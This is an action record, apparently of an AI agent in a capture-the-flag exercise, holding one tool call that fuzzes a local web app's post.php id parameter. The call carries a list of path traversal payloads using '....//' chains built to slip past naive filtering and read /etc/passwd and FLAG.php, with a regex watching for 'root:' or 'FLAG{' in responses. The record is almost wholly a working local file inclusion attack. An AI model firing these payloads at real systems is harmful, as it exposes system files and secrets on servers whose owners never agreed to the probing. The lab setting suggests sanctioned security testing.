# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":5,"fuzztag":true,"max-body-size":600,"max-requests":12,"regexp-match":"root:|FLAG\\{|Post not found","url":"http://127.0.0.1:32875/post.php?id={{params(payload)}}","variables":{"payload":["....//....//....//....//etc/passwd","....//....//etc/passwd","....//....//....//etc/passwd","....//....//....//....//....//etc/passwd","....//FLAG.php","....//....//FLAG.php","....//....//....//FLAG.php","....//....//....//....//FLAG.php","....//....//....//....//....//FLAG.php","....//....//....//....//....//....//FLAG.php","....//....//....//....//....//....//....//FLAG.php","....//....//....//....//....//....//....//....//FLAG.php"]}},"identifier":"lfi_dotdotslash_chains"}
```

